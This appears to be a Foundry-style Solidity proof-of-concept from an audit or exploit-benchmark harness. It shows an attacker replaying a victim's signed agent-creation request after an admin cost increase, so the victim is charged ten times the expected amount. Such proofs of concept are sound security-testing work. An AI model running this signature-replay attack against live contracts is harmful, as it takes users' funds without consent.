// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_394_L10_r1 is ExhibitHarness {
    uint256 constant PK = 0xA11CE;
    bytes32 constant PROJECT_ID = keccak256("replay-after-cost-change");
    string constant PROPOSAL = "base64Proposal";
    string constant SERVER_URL = "https://app.crestal.network";

    function exploit() internal override {
        address victim = vm.addr(PK);
        address attacker = address(0xBEEF);

        _setup(victim);
        bytes memory sig = _sign();
        _raiseCost();
        _register(victim, attacker);
        _attack(attacker, sig);
        _assertLoss(victim);
    }

    function _setup(address victim) private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        mockToken.mint(victim, 5000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), 5000e18);
    }

    function _sign() private view returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(PROJECT_ID, PROPOSAL, SERVER_URL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(PK, digest);
        return abi.encodePacked(r, s, v);
    }

    function _raiseCost() private {
        blueprint.setCreateAgentTokenCost(address(mockToken), 1000e18);
    }

    function _register(address victim, address attacker) private {
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_front_run", 1);
        _impact("cond_admin_action", 1);
    }

    function _attack(address attacker, bytes memory sig) private {
        vm.prank(attacker);
        blueprint.createAgentWithTokenWithSig(
            PROJECT_ID, PROPOSAL, address(0), SERVER_URL, address(mockToken), sig
        );
    }

    function _assertLoss(address victim) private view {
        assertEq(mockToken.balanceOf(victim), 4000e18, "victim should have been charged new cost 1000e18");
    }
}
